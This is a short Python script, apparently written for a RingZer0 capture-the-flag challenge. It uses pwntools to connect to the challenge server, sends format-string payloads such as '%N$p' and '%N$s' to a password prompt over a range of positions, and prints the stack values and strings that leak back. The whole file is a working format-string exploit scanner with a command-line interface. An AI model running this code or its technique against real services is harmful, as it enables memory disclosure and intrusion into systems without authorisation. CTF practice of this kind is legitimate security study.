#!/usr/bin/env python3
from pwn import remote, context
import re
import sys
import time

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10109


def ask(payload: bytes) -> bytes:
    r = remote(HOST, PORT, timeout=10)
    r.recvuntil(b"Password:", timeout=5)
    r.sendline(payload)
    time.sleep(0.05)
    data = r.recv(timeout=3)
    r.close()
    return data


def clean(data: bytes) -> str:
    data = data.replace(b"\x00", b"")
    return data.decode("latin1", "replace").replace("\r", "")


def scan_p(start: int, end: int) -> None:
    for i in range(start, end + 1):
        payload = f"@@%{i}$p@@".encode()
        out = clean(ask(payload))
        m = re.search(r"@@(.*?)@@", out)
        val = m.group(1) if m else out.strip()
        print(f"{i:04d} {val}")


def scan_s(start: int, end: int) -> None:
    for i in range(start, end + 1):
        payload = f"@@%{i}$s@@".encode()
        out = clean(ask(payload))
        m = re.search(r"@@(.*?)@@", out, re.S)
        val = (m.group(1) if m else out.strip()).replace("\n", "\\n")
        if val and "(null)" not in val:
            print(f"{i:04d} {val[:240]}")


if __name__ == "__main__":
    mode = sys.argv[1]
    start = int(sys.argv[2])
    end = int(sys.argv[3])
    if mode == "p":
        scan_p(start, end)
    elif mode == "s":
        scan_s(start, end)
    else:
        raise SystemExit("usage: fmt_scan.py p|s start end")
